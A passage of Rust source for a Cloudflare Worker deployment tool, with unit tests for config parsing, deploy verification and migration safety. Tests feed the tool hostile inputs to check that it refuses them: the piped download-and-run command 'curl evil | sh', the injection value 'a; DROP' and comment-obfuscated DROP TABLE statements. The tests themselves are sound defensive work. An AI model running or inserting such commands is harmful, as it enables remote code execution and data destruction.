        return Err(errors.join("; "));
    }
    names.sort();
    names.dedup();
    Ok(names)
}

/// Extract Worker secret NAMES from a secrets-list REST response.
/// Values are never present in list responses; names only.
pub fn extract_secret_names(payload: &Value) -> Vec<String> {
    let mut names: Vec<String> = payload
        .get("result")
        .and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(|s| s.get("name").and_then(Value::as_str))
                .map(|s| s.to_string())
                .collect()
        })
        .unwrap_or_default();
    names.sort();
    names.dedup();
    names
}

fn sanitize_target_id(project: &str) -> String {
    let mut out = String::new();
    for c in project.chars() {
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
            out.push(c.to_ascii_lowercase());
        } else if !out.ends_with('-') {
            out.push('-');
        }
    }
    let value = out.trim_matches('-');
    let value = if value.is_empty() { "project" } else { value };
    // Lossy sanitizing (case folding, replaced characters) could map two
    // different project names to one ID; disambiguate only then, so IDs of
    // already-adopted plain names stay stable.
    if value == project {
        value.into()
    } else {
        format!(
            "{value}-{}",
            &blake3::hash(project.as_bytes()).to_hex().as_str()[..8]
        )
    }
}

// ─── Post-deploy Worker verification (4.8) ─────────────────

/// One route a Wrangler config declares for its Worker (`route` or
/// `routes`, top level only).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DeclaredRoute {
    pub pattern: String,
    /// `custom_domain: true`: a Workers Custom Domain (`pattern` is a host).
    pub custom_domain: bool,
    pub zone_id: Option<String>,
    pub zone_name: Option<String>,
}

impl DeclaredRoute {
    /// Host part of the pattern (`*.example.com/api/*` -> `*.example.com`).
    pub fn host(&self) -> &str {
        let rest = self
            .pattern
            .split_once("://")
            .map_or(self.pattern.as_str(), |(_, rest)| rest);
        rest.split('/').next().unwrap_or(rest)
    }
}

/// What a pinned Wrangler config says should be live after a deploy.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct DeclaredWorker {
    pub name: Option<String>,
    pub routes: Vec<DeclaredRoute>,
}

fn declared_route(value: &Value) -> Option<DeclaredRoute> {
    match value {
        Value::String(pattern) => Some(DeclaredRoute {
            pattern: pattern.clone(),
            custom_domain: false,
            zone_id: None,
            zone_name: None,
        }),
        Value::Object(map) => Some(DeclaredRoute {
            pattern: map.get("pattern")?.as_str()?.to_string(),
            custom_domain: map
                .get("custom_domain")
                .and_then(Value::as_bool)
                .unwrap_or(false),
            zone_id: map
                .get("zone_id")
                .and_then(Value::as_str)
                .map(str::to_string),
            zone_name: map
                .get("zone_name")
                .and_then(Value::as_str)
                .map(str::to_string),
        }),
        _ => None,
    }
}

/// Worker name and top-level routes declared by a parsed Wrangler config.
/// Environment-specific (`env.<name>`) routes are not considered: the
/// deploy script's environment is not known to Vaultly.
pub fn declared_worker(config: &Value) -> DeclaredWorker {
    let mut routes = Vec::new();
    if let Some(route) = config.get("route").and_then(declared_route) {
        routes.push(route);
    }
    if let Some(list) = config.get("routes").and_then(Value::as_array) {
        routes.extend(list.iter().filter_map(declared_route));
    }
    DeclaredWorker {
        name: config
            .get("name")
            .and_then(Value::as_str)
            .map(str::to_string),
        routes,
    }
}

/// [`declared_worker`] of the Wrangler config file at `config_path`.
pub fn read_declared_worker(config_path: &Path) -> Result<DeclaredWorker, String> {
    Ok(declared_worker(&read_wrangler_config(config_path)?))
}

/// Routes of one zone as listed by the API: pattern and Worker script.
pub type LiveRoutes = Vec<(String, Option<String>)>;

/// Read-only Cloudflare state observed after a Worker deploy. `None` means
/// the API could not be read (the check is then unverified, not failed).
#[derive(Debug, Clone, Default)]
pub struct ObservedWorker {
    /// Worker scripts in the account: name and `modified_on`.
    pub scripts: Option<Vec<(String, Option<String>)>>,
    /// Custom domains for the Worker: hostname and service.
    pub custom_domains: Option<Vec<(String, String)>>,
    /// Per declared zone-route pattern: the routes of its zone (pattern and
    /// script).
    pub zone_routes: Vec<(String, Option<LiveRoutes>)>,
}

/// Result of comparing a deploy's live state with the pinned config.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct WorkerCheck {
    /// Live state contradicts the pinned config: the deploy failed.
    pub mismatches: Vec<String>,
    /// Checks that could not be made (API not readable with this token).
    pub unverified: Vec<String>,
}

/// Clock skew tolerated between this machine and Cloudflare when deciding
/// whether the Worker was modified by this deploy.
pub const WORKER_MODIFIED_SKEW_SECS: i64 = 300;

/// Compare the live Worker state with the adopted target's pinned config.
/// Pure: every input is passed in, so the policy is unit-testable.
pub fn compare_worker_deployment(
    project: &str,
    declared: &DeclaredWorker,
    observed: &ObservedWorker,
    started: chrono::DateTime<chrono::Utc>,
) -> WorkerCheck {
    let mut check = WorkerCheck::default();
    match declared.name.as_deref() {
        Some(name) if name == project => {}
        Some(name) => check.mismatches.push(format!(
            "the pinned config names Worker '{name}', not the adopted '{project}'"
        )),
        None => check
            .mismatches
            .push("the pinned config declares no Worker name".to_string()),
    }
    match &observed.scripts {
        None => check
            .unverified
            .push("the account's Worker list could not be read".to_string()),
        Some(scripts) => match scripts.iter().find(|(name, _)| name == project) {
            None => check.mismatches.push(format!(
                "Worker '{project}' does not exist in the target account after the deploy"
            )),
            Some((_, modified)) => {
                let modified = modified
                    .as_deref()
                    .and_then(|m| chrono::DateTime::parse_from_rfc3339(m).ok());
                match modified {
                    None => check.unverified.push(format!(
                        "Worker '{project}' has no readable modification time"
                    )),
                    Some(at)
                        if at.with_timezone(&chrono::Utc)
                            < started - chrono::Duration::seconds(WORKER_MODIFIED_SKEW_SECS) =>
                    {
                        check.mismatches.push(format!(
                            "Worker '{project}' was not updated by this deploy (last modified {})",
                            at.to_rfc3339()
                        ))
                    }
                    Some(_) => {}
                }
            }
        },
    }
    for route in &declared.routes {
        if route.custom_domain {
            let host = route.host();
            match &observed.custom_domains {
                None => check
                    .unverified
                    .push(format!("custom domain '{host}' could not be checked")),
                Some(domains) => match domains.iter().find(|(h, _)| h.eq_ignore_ascii_case(host)) {
                    Some((_, service)) if service == project => {}
                    Some((_, service)) => check.mismatches.push(format!(
                        "custom domain '{host}' is attached to Worker '{service}', not '{project}'"
                    )),
                    None => check.mismatches.push(format!(
                        "custom domain '{host}' is not attached to Worker '{project}'"
                    )),
                },
            }
            continue;
        }
        let live = observed
            .zone_routes
            .iter()
            .find(|(pattern, _)| *pattern == route.pattern)
            .and_then(|(_, routes)| routes.as_ref());
        match live {
            None => check
                .unverified
                .push(format!("route '{}' could not be checked", route.pattern)),
            Some(routes) => match routes.iter().find(|(p, _)| *p == route.pattern) {
                Some((_, Some(script))) if script == project => {}
                Some((_, script)) => check.mismatches.push(format!(
                    "route '{}' runs Worker '{}', not '{project}'",
                    route.pattern,
                    script.as_deref().unwrap_or("(none)")
                )),
                None => check.mismatches.push(format!(
                    "route '{}' is not attached to Worker '{project}'",
                    route.pattern
                )),
            },
        }
    }
    check
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn target_script_workdir_uses_nested_target_without_workspace_package() {
        let workspace = tempfile::tempdir().unwrap();
        let project = workspace.path().join("trace-platform");
        fs::create_dir(&project).unwrap();
        fs::write(
            project.join("package.json"),
            r#"{"scripts":{"migrate:apply":"wrangler d1 migrations apply DB --remote"}}"#,
        )
        .unwrap();
        let cwd = target_script_workdir(workspace.path(), &project, "migrate:apply").unwrap();
        assert_eq!(cwd, crate::platform::canonicalize(&project).unwrap());
    }

    #[test]
    fn target_script_workdir_never_uses_another_workspace_package() {
        let workspace = tempfile::tempdir().unwrap();
        let project = workspace.path().join("trace-platform");
        fs::create_dir(&project).unwrap();
        fs::write(
            workspace.path().join("package.json"),
            r#"{"scripts":{"migrate:apply":"wrong-application"}}"#,
        )
        .unwrap();
        fs::write(
            project.join("package.json"),
            r#"{"scripts":{"smoke":"node smoke.js"}}"#,
        )
        .unwrap();
        let err = target_script_workdir(workspace.path(), &project, "migrate:apply").unwrap_err();
        assert!(err.contains("not defined in target package.json"), "{err}");
        assert!(err.contains("trace-platform"), "{err}");
        assert_eq!(
            target_script_workdir(workspace.path(), &project, "smoke").unwrap(),
            crate::platform::canonicalize(&project).unwrap()
        );
    }

    #[test]
    fn target_script_workdir_rejects_outside_workspace() {
        let workspace = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        let err = target_script_workdir(workspace.path(), outside.path(), "smoke").unwrap_err();
        assert!(
            err.contains("must be inside the current workspace"),
            "{err}"
        );
        let link = workspace.path().join("escaped-target");
        crate::platform::testing::symlink(outside.path(), &link);
        let err = target_script_workdir(workspace.path(), &link, "smoke").unwrap_err();
        assert!(
            err.contains("must be inside the current workspace"),
            "{err}"
        );
    }

    #[test]
    fn target_script_workdir_keeps_repository_root_and_invalid_package_behavior() {
        let workspace = tempfile::tempdir().unwrap();
        let package = workspace.path().join("package.json");
        fs::write(&package, r#"{"scripts":{"smoke":"node smoke.js"}}"#).unwrap();
        assert_eq!(
            target_script_workdir(workspace.path(), workspace.path(), "smoke").unwrap(),
            crate::platform::canonicalize(workspace.path()).unwrap()
        );
        fs::write(&package, "invalid json").unwrap();
        assert!(
            target_script_workdir(workspace.path(), workspace.path(), "smoke")
                .unwrap_err()
                .contains("invalid target package.json")
        );
    }

    fn target() -> DeploymentTarget {
        DeploymentTarget {
            id: "site-prod".into(),
            provider: DeploymentProvider::Pages,
            vault: "cf-main".into(),
            account_id: "10ce11a119a2e4fa37d71ebfab30ab26".into(),
            project: "site".into(),
            project_dir: "/tmp/site".into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: "dist".into(),
            branch: Some("main".into()),
            worker_package_deploy: false,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            allow_create: false,
            pinned_files: Vec::new(),
            publish_source_maps: None,
            accepted_migrations: Vec::new(),
            created_at: "2026-01-01T00:00:00Z".into(),
        }
    }

    #[test]
    fn declared_worker_reads_name_route_and_routes() {
        let config = serde_json::json!({
            "name": "api",
            "route": "api.example.com/v1/*",
            "routes": [
                "example.com/hook",
                {"pattern": "app.example.com", "custom_domain": true},
                {"pattern": "x.example.org/*", "zone_name": "example.org"},
                {"pattern": "y.example.net/*", "zone_id": "0123456789abcdef0123456789abcdef"},
                42
            ],
            "env": {"staging": {"routes": ["staging.example.com/*"]}}
        });
        let declared = declared_worker(&config);
        assert_eq!(declared.name.as_deref(), Some("api"));
        let patterns: Vec<&str> = declared.routes.iter().map(|r| r.pattern.as_str()).collect();
        assert_eq!(
            patterns,
            vec![
                "api.example.com/v1/*",
                "example.com/hook",
                "app.example.com",
                "x.example.org/*",
                "y.example.net/*"
            ]
        );
        assert!(declared.routes[2].custom_domain);
        assert_eq!(declared.routes[3].zone_name.as_deref(), Some("example.org"));
        assert_eq!(declared.routes[0].host(), "api.example.com");
        assert_eq!(
            DeclaredRoute {
                pattern: "https://*.example.com/a".into(),
                custom_domain: false,
                zone_id: None,
                zone_name: None
            }
            .host(),
            "*.example.com"
        );
    }

    #[test]
    fn worker_comparison_flags_mismatches_and_unverifiable_checks() {
        let started = chrono::DateTime::parse_from_rfc3339("2026-06-01T12:00:00Z")
            .unwrap()
            .with_timezone(&chrono::Utc);
        let declared = DeclaredWorker {
            name: Some("api".into()),
            routes: vec![
                DeclaredRoute {
                    pattern: "app.example.com".into(),
                    custom_domain: true,
                    zone_id: None,
                    zone_name: None,
                },
                DeclaredRoute {
                    pattern: "example.com/api/*".into(),
                    custom_domain: false,
                    zone_id: None,
                    zone_name: None,
                },
            ],
        };
        let good = ObservedWorker {
            scripts: Some(vec![
                ("other".into(), Some("2020-01-01T00:00:00Z".into())),
                ("api".into(), Some("2026-06-01T12:01:00Z".into())),
            ]),
            custom_domains: Some(vec![("APP.example.com".into(), "api".into())]),
            zone_routes: vec![(
                "example.com/api/*".into(),
                Some(vec![("example.com/api/*".into(), Some("api".into()))]),
            )],
        };
        assert_eq!(
            compare_worker_deployment("api", &declared, &good, started),
            WorkerCheck::default()
        );
        // Within the clock-skew tolerance still counts as this deploy.
        let mut skewed = good.clone();
        skewed.scripts = Some(vec![("api".into(), Some("2026-06-01T11:57:00Z".into()))]);
        assert!(
            compare_worker_deployment("api", &declared, &skewed, started)
                .mismatches
                .is_empty()
        );

        let mut bad = good.clone();
        bad.scripts = Some(vec![("api".into(), Some("2026-05-01T00:00:00Z".into()))]);
        bad.custom_domains = Some(vec![("app.example.com".into(), "evil".into())]);
        bad.zone_routes = vec![(
            "example.com/api/*".into(),
            Some(vec![("example.com/api/*".into(), Some("evil".into()))]),
        )];
        let check = compare_worker_deployment("api", &declared, &bad, started);
        assert_eq!(check.mismatches.len(), 3, "{check:?}");
        assert!(check.mismatches[0].contains("not updated by this deploy"));
        assert!(check.mismatches[1].contains("attached to Worker 'evil'"));
        assert!(check.mismatches[2].contains("runs Worker 'evil'"));

        let mut missing = good.clone();
        missing.scripts = Some(vec![("other".into(), None)]);
        missing.custom_domains = Some(Vec::new());
        missing.zone_routes = vec![("example.com/api/*".into(), Some(Vec::new()))];
        let check = compare_worker_deployment("api", &declared, &missing, started);
        assert_eq!(check.mismatches.len(), 3, "{check:?}");
        assert!(check.mismatches[0].contains("does not exist"));

        let renamed = DeclaredWorker {
            name: Some("api-v2".into()),
            routes: Vec::new(),
        };
        let check = compare_worker_deployment("api", &renamed, &good, started);
        assert!(
            check.mismatches[0].contains("names Worker 'api-v2'"),
            "{check:?}"
        );

        // Nothing readable: unverified, never a failure.
        let unknown = ObservedWorker {
            scripts: None,
            custom_domains: None,
            zone_routes: vec![("example.com/api/*".into(), None)],
        };
        let check = compare_worker_deployment("api", &declared, &unknown, started);
        assert!(check.mismatches.is_empty(), "{check:?}");
        assert_eq!(check.unverified.len(), 3, "{check:?}");
    }

    #[test]
    fn target_validation_accepts_fixed_metadata() {
        assert!(target().validate().is_ok());
    }

    #[test]
    fn target_validation_rejects_output_escape() {
        let mut value = target();
        value.output_dir = "../secrets".into();
        assert!(value.validate().is_err());
    }

    #[test]
    fn target_serialization_never_contains_credentials() {
        let encoded = serde_json::to_string(&target()).unwrap();
        assert!(!encoded.contains("TOKEN"));
        assert!(encoded.contains("site-prod"));
    }

    #[test]
    fn jsonc_parser_ignores_comments_but_preserves_strings() {
        let value = parse_wrangler_config(
            Path::new("wrangler.jsonc"),
            r#"{ // comment
              "name": "https://example.test//not-comment", /* block */
              "main": "src/index.ts",
              "routes": ["a/*", "b",],
            }"#,
        )
        .unwrap();
        assert_eq!(value["name"], "https://example.test//not-comment");
        assert_eq!(value["main"], "src/index.ts");
        // Wrangler's parseJSONC accepts trailing commas; so must Vaultly.
        assert_eq!(value["routes"][1], "b");
        assert!(parse_wrangler_config(Path::new("wrangler.json"), "{\"a\": 1 /* open").is_err());
        assert!(parse_wrangler_config(Path::new("wrangler.json"), "[1]").is_err());
    }

    #[test]
    fn toml_parser_reads_top_level_wrangler_identity_fields() {
        let value = parse_wrangler_config(
            Path::new("wrangler.toml"),
            r#"
name = 'site'
pages_build_output_dir = "dist" # comment
compatibility_flags = [
  "nodejs_compat",
]
description = """
name = "not-the-name"
"""
[vars]
IGNORED = "value"
"#,
        )
        .unwrap();
        assert_eq!(value["name"], "site");
        assert_eq!(value["pages_build_output_dir"], "dist");
        assert_eq!(value["compatibility_flags"][0], "nodejs_compat");
        assert!(value.get("IGNORED").is_none());
        assert_eq!(value["vars"]["IGNORED"], "value");
    }

    #[test]
    fn target_id_sanitization_is_stable_and_safe() {
        assert!(sanitize_target_id("Gate 2027/API").starts_with("gate-2027-api-"));
        assert_eq!(sanitize_target_id("___"), "___");
        assert_eq!(sanitize_target_id("my-worker"), "my-worker");
        // Lossy sanitizing gets a hash suffix so distinct names never collide.
        assert_ne!(sanitize_target_id("API"), sanitize_target_id("api"));
        assert_ne!(sanitize_target_id("a/b"), sanitize_target_id("a-b"));
        assert_eq!(sanitize_target_id("API"), sanitize_target_id("API"));
    }

    #[test]
    fn generated_target_ids_are_account_scoped() {
        let spec = DiscoveredDeploymentSpec {
            provider: DeploymentProvider::Worker,
            project: "same-name".into(),
            project_dir: PathBuf::from("/tmp/project"),
            build_command: "npm run build".into(),
            output_dir: ".".into(),
            worker_package_deploy: true,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
        };
        assert_ne!(
            spec.target_id("aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
            spec.target_id("bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb")
        );
    }

    #[test]
    fn approved_script_table_is_closed_and_confirm_gated() {
        // Known entry points resolve with the right mutation class.
        let migrate = approved_target_script("migrate:apply").expect("migrate:apply approved");
        assert!(migrate.mutating);
        assert_eq!(migrate.confirm_word, Some("APPLY"));
        let check = approved_target_script("check:migrations").expect("check approved");
        assert!(!check.mutating);
        assert_eq!(check.confirm_word, None);
        // Anything else is rejected — agents can never smuggle a command in.
        assert!(approved_target_script("deploy").is_none());
        assert!(approved_target_script("migrate:apply ").is_none());
        assert!(approved_target_script("MIGRATE:APPLY").is_none());
        assert!(approved_target_script("curl evil | sh").is_none());
        assert!(approved_target_script("").is_none());
    }

    #[test]
    fn migration_file_names_follow_numbered_convention() {
        assert!(is_migration_file("0138_import_verified_ga_pyqs.sql"));
        assert!(is_migration_file("0000_initial.sql"));
        assert!(!is_migration_file("seed.sql"));
        assert!(!is_migration_file("_journal.json"));
        assert!(!is_migration_file("0138_import.sql.bak"));
    }

    #[test]
    fn pending_diff_is_local_minus_remote_sorted() {
        let local = vec![
            "0002_b.sql".into(),
            "0001_a.sql".into(),
            "0003_c.sql".into(),
        ];
        let applied = vec!["0001_a.sql".into()];
        assert_eq!(
            pending_migrations(&local, &applied),
            vec!["0002_b.sql", "0003_c.sql"]
        );
        let none: Vec<String> = vec![];
        assert!(pending_migrations(&local, &local).is_empty());
        assert_eq!(pending_migrations(&none, &applied), Vec::<String>::new());
    }

    #[test]
    fn safety_verdict_flags_unguarded_destructive_sql() {
        let safe = migration_safety_verdict(
            "0138_import_verified_ga_pyqs.sql",
            "INSERT INTO questions (id) VALUES (1) ON CONFLICT(id) DO UPDATE SET id=1;",
        );
        assert!(safe.safe);
        let drop_table = migration_safety_verdict("0099_wipe.sql", "DROP TABLE users;");
        assert!(!drop_table.safe);
        assert!(drop_table.reason.contains("WITHOUT"));
        let delete = migration_safety_verdict("0099_wipe.sql", "DELETE FROM users WHERE 1=1;");
        assert!(!delete.safe);
        // update_at-style words and upserts must not false-positive.
        let upsert = migration_safety_verdict(
            "x.sql",
            "SELECT updated_at FROM t; -- refresh updated_at column",
        );
        assert!(upsert.safe);
    }

    #[test]
    fn target_exec_keys_are_scoped_per_script() {
        let read_only = super::target_exec_allowed_keys_for("check:migrations");
        assert!(!read_only.iter().any(|k| k == "D1_BACKUP_PASSPHRASE"));
        assert!(read_only.iter().any(|k| k == "CLOUDFLARE_ACCOUNT_ID"));
        // Authentication keys are chosen by the engine (one method only).
        assert!(!read_only.iter().any(|k| k.starts_with("CLOUDFLARE_API")));
        // purge:test-accounts is Cloudflare-only by design (docs match).
        let purge = super::target_exec_allowed_keys_for("purge:test-accounts");
        assert!(!purge.iter().any(|k| k.starts_with("D1_BACKUP_")));
        let backup = super::target_exec_allowed_keys_for("backup:d1");
        assert!(backup.iter().any(|k| k == "D1_BACKUP_PASSPHRASE"));
        // The guarded sequence and the watchdog both read the latest backup.
        for script in ["migrate:apply", "watchdog"] {
            let keys = super::target_exec_allowed_keys_for(script);
            assert!(
                keys.iter().any(|k| k == "D1_BACKUP_PASSPHRASE"),
                "{script} must receive the backup passphrase"
            );
            assert!(
                keys.iter().any(|k| k == "D1_BACKUP_R2_BUCKET"),
                "{script} must receive the backup bucket"
            );
            assert!(
                keys.iter().any(|k| k == "D1_BACKUP_OBJECT_KEY"),
                "{script} must receive the optional backup object pin"
            );
        }
    }

    #[test]
    fn safety_verdict_ignores_comments_and_keeps_approved_file_strict() {
        let commented_guard = migration_safety_verdict(
            "0100_drop.sql",
            "-- CREATE TRIGGER IF NOT EXISTS _migration_guard_abort RAISE(ABORT)\nDROP TABLE users;",
        );
        assert!(
            !commented_guard.safe,
            "guard tokens in a comment must not mark SQL safe"
        );

        let hidden_destructive =
            migration_safety_verdict("0101_safe.sql", "/* DROP TABLE users; */ SELECT 1;");
        assert!(hidden_destructive.safe);

        let extra_destructive = migration_safety_verdict(
            "0047_coin_debt_and_two_extra_attempts.sql",
            "DROP INDEX IF EXISTS uq_gamification_purchase_activity; DROP TABLE users;",
        );
        assert!(!extra_destructive.safe);
        // No filename-keyed exemption: the same index drop is refused under
        // any name, including the formerly exempted one.
        let index_only = migration_safety_verdict(
            "0047_coin_debt_and_two_extra_attempts.sql",
            "DROP INDEX IF EXISTS uq_gamification_purchase_activity;",
        );
        assert!(!index_only.safe);
    }

    #[test]
    fn safety_verdict_accepts_guarded_destructive_sql() {
        let sql = "DROP TABLE legacy; CREATE TRIGGER IF NOT EXISTS _migration_guard_abort \
                   BEFORE DELETE ON legacy BEGIN SELECT RAISE(ABORT, 'has rows'); END;";
        let verdict = migration_safety_verdict("0014_clean_database_reset.sql", sql);
        assert!(verdict.safe);
        assert!(verdict.reason.contains("guarded"));
    }

    #[test]
    fn d1_bindings_parse_from_jsonc_config() {
        let dir = std::env::temp_dir().join("vaultly-d1-test");
        std::fs::create_dir_all(&dir).unwrap();
        let cfg = dir.join("wrangler.jsonc");
        std::fs::write(
            &cfg,
            r#"{
              // comment
              "name": "api",
              "d1_databases": [
                { "binding": "DB", "database_name": "gate-2027-db",
                  "database_id": "9bb6d96e-8044-41f0-88ce-fe4c9f1e1491",
                  "migrations_dir": "../../packages/db/drizzle" }
              ]
            }"#,
        )
        .unwrap();
        let bindings = wrangler_d1_bindings(&cfg).unwrap();
        assert_eq!(bindings.len(), 1);
        assert_eq!(bindings[0].database_name, "gate-2027-db");
        assert_eq!(
            bindings[0].migrations_dir.as_deref(),
            Some("../../packages/db/drizzle")
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn d1_bindings_parse_from_toml_sections() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("wrangler.toml");
        fs::write(
            &cfg,
            "name = 'api'\nmain = 'src/index.ts'\n[[d1_databases]]\nbinding = 'DB'\n\
             database_name = 'gate-2027-db'\ndatabase_id = 'abc123'\n\
             migrations_dir = './drizzle'\n[vars]\nX = 'y'\n",
        )
        .unwrap();
        let parsed = wrangler_d1_bindings(&cfg).unwrap();
        assert_eq!(parsed.len(), 1);
        assert_eq!(parsed[0].binding, "DB");
        assert_eq!(parsed[0].database_id, "abc123");
        assert_eq!(parsed[0].migrations_dir.as_deref(), Some("./drizzle"));
        fs::write(&cfg, "name = 'x'\n").unwrap();
        assert!(wrangler_d1_bindings(&cfg).unwrap().is_empty());
    }

    #[test]
    fn d1_query_name_extraction_handles_all_shapes() {
        // Wrangler CLI shape: array of query responses.
        let array_shape =
            serde_json::json!([{"results": [{"name": "0001_a.sql"}], "success": true}]);
        assert_eq!(
            extract_applied_migration_names(&array_shape),
            vec!["0001_a.sql"]
        );
        // REST API shape: envelope whose `result` holds the responses.
        let rest_shape = serde_json::json!({
            "success": true,
            "result": [{"results": [{"name": "0002_b.sql"}], "success": true}]
        });
        assert_eq!(
            extract_applied_migration_names(&rest_shape),
            vec!["0002_b.sql"]
        );
        // Single response object.
        let single = serde_json::json!({"results": [{"name": "0003_c.sql"}], "success": true});
        assert_eq!(extract_applied_migration_names(&single), vec!["0003_c.sql"]);
        assert!(extract_applied_migration_names(&serde_json::json!({})).is_empty());
    }

    #[test]
    fn d1_migration_query_parse_handles_success_and_fresh_db() {
        let ok = serde_json::json!([{
            "results": [{"name": "0001_a.sql"}, {"name": "0002_b.sql"}],
            "success": true
        }]);
        assert_eq!(
            parse_d1_migration_query(&ok, "d1_migrations").unwrap(),
            vec!["0001_a.sql", "0002_b.sql"]
        );
        // REST envelope shape (the actual api.cloudflare.com response).
        let rest = serde_json::json!({
            "success": true,
            "errors": [],
            "result": [{
                "results": [{"name": "0001_a.sql"}],
                "success": true
            }]
        });
        assert_eq!(
            parse_d1_migration_query(&rest, "d1_migrations").unwrap(),
            vec!["0001_a.sql"]
        );
        // Fresh database: no tracking table yet → zero applied, not an error.
        let fresh = serde_json::json!([{
            "success": false,
            "errors": [{"message": "no such table: d1_migrations (code: 7500)"}]
        }]);
        assert_eq!(
            parse_d1_migration_query(&fresh, "d1_migrations").unwrap(),
            Vec::<String>::new()
        );
        // REST envelope shape for a fresh database: top-level failure with
        // an empty result array (exactly what provisioning leaves behind).
        let fresh_envelope = serde_json::json!({
            "success": false,
            "errors": [{"message": "no such table: d1_migrations (code: 7500)"}],
            "result": []
        });
        assert_eq!(
            parse_d1_migration_query(&fresh_envelope, "d1_migrations").unwrap(),
            Vec::<String>::new()
        );
        let empty_success_envelope = serde_json::json!({
            "success": true,
            "errors": [],
            "result": []
        });
        assert_eq!(
            parse_d1_migration_query(&empty_success_envelope, "d1_migrations").unwrap(),
            Vec::<String>::new()
        );
        // Any other API failure surfaces as an error string.
        let denied = serde_json::json!([{
            "success": false,
            "errors": [{"message": "not authorized (code: 7403)"}]
        }]);
        assert!(parse_d1_migration_query(&denied, "d1_migrations").is_err());
    }

    #[test]
    fn secret_names_extract_names_only() {
        let payload = serde_json::json!({"result": [
            {"name": "AUTH_SIGNING_SECRET"}, {"name": "UPI_ID"}
        ]});
        assert_eq!(
            extract_secret_names(&payload),
            vec!["AUTH_SIGNING_SECRET", "UPI_ID"]
        );
        assert!(extract_secret_names(&serde_json::json!({})).is_empty());
    }

    #[test]
    fn r2_bindings_parse_from_jsonc_config() {
        let dir = std::env::temp_dir().join("vaultly-r2-test");
        std::fs::create_dir_all(&dir).unwrap();
        let cfg = dir.join("wrangler.jsonc");
        std::fs::write(
            &cfg,
            r#"{
              // comment
              "name": "api",
              "r2_buckets": [
                { "binding": "MEDIA", "bucket_name": "postly-media" },
                { "binding": "CONTENT_BUCKET", "bucket_name": "gate-2027-content",
                  "preview_bucket_name": "gate-2027-content-preview" },
                { "binding": "BACKUPS", "bucket_name": "gate-2027-d1-backups", "remote": true }
              ]
            }"#,
        )
        .unwrap();
        let bindings = wrangler_r2_bindings(&cfg).unwrap();
        assert_eq!(bindings.len(), 3);
        assert_eq!(bindings[0].bucket_name, "postly-media");
        assert!(bindings[0].preview_bucket_name.is_none());
        assert!(!bindings[0].remote);
        assert_eq!(
            bindings[1].preview_bucket_name.as_deref(),
            Some("gate-2027-content-preview")
        );
        assert!(bindings[2].remote);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn r2_bindings_parse_from_toml_sections() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("wrangler.toml");
        fs::write(
            &cfg,
            "name = 'api'\n[[r2_buckets]]\nbinding = 'MEDIA'\nbucket_name = 'postly-media'\n\
             [[r2_buckets]]\nbinding = 'B'\nbucket_name = 'b2'\nremote = true\njurisdiction = 'eu'\n",
        )
        .unwrap();
        let parsed = wrangler_r2_bindings(&cfg).unwrap();
        assert_eq!(parsed[1].jurisdiction.as_deref(), Some("eu"));
        assert_eq!(parsed.len(), 2);
        assert_eq!(parsed[0].binding, "MEDIA");
        assert!(!parsed[0].remote);
        assert!(parsed[1].remote);
        fs::write(&cfg, "name = 'x'\n").unwrap();
        assert!(wrangler_r2_bindings(&cfg).unwrap().is_empty());
    }

    #[test]
    fn patch_d1_id_rewrites_jsonc_preserving_rest() {
        let raw = "{\n  // keep me\n  \"name\": \"cloud\",\n  \"d1_databases\": [\n    {\n      \"binding\": \"DB\",\n      \"database_name\": \"omnipulse-cloud\",\n      \"database_id\": \"11111111-2222-4333-8444-555555555555\",\n      \"migrations_dir\": \"db\"\n    }\n  ]\n}\n";
        let patched = patch_d1_database_id(
            raw,
            ConfigFormat::Json,
            "omnipulse-cloud",
            "aaaaaaaa-bbbb-4ccc-dddd-eeeeeeeeeeee",
        )
        .unwrap();
        assert!(patched.contains("// keep me"));
        assert!(patched.contains("\"database_id\": \"aaaaaaaa-bbbb-4ccc-dddd-eeeeeeeeeeee\""));
        assert!(!patched.contains("11111111-2222-4333-8444-555555555555"));
        assert!(patched.contains("\"migrations_dir\": \"db\""));
    }

    #[test]
    fn patch_d1_id_rewrites_toml_preserving_comments() {
        let raw = "name = \"web\"\n[[d1_databases]]\nbinding = \"DB\" # keep\n\
                   database_name = \"gateandtech-allinone-db\"\n\
                   database_id = \"52812ef8-984c-4509-8947-1ff3b66a73a9\"\n";
        let patched =
            patch_d1_database_id(raw, ConfigFormat::Toml, "gateandtech-allinone-db", "abc123")
                .unwrap();
        assert!(patched.contains("# keep"));
        assert!(patched.contains("database_id = \"abc123\""));
        assert!(!patched.contains("52812ef8"));
    }

    #[test]
    fn patch_d1_id_fails_safe() {
        let raw = "{\"d1_databases\": [{\"binding\": \"DB\", \"database_name\": \"a\", \"database_id\": \"b\"}]}";
        let json = ConfigFormat::Json;
        assert!(patch_d1_database_id(raw, json, "missing", "c").is_err());
        assert!(patch_d1_database_id(raw, json, "a; DROP", "c").is_err());
        assert!(patch_d1_database_id("{\"name\": \"x\"}", json, "a", "c").is_err());
        assert!(patch_d1_database_id("name = 'x'\n", ConfigFormat::Toml, "a", "c").is_err());
        // Format comes from the caller (file extension), never text sniffing.
        assert!(patch_d1_database_id(raw, ConfigFormat::Toml, "a", "c").is_err());
    }

    #[test]
    fn safety_verdict_comments_are_separators_not_glue() {
        for sql in [
            "DROP/**/TABLE users;",
            "DELETE/**/FROM users;",
            "DROP--x\nTABLE users;",
            "ALTER TABLE users DROP/* c */COLUMN email;",
        ] {
            let verdict = migration_safety_verdict("0100_x.sql", sql);
            assert!(!verdict.safe, "{sql} must be flagged: {}", verdict.reason);
        }
    }

    #[test]
    fn safety_verdict_ignores_markers_inside_literals() {
        for sql in [
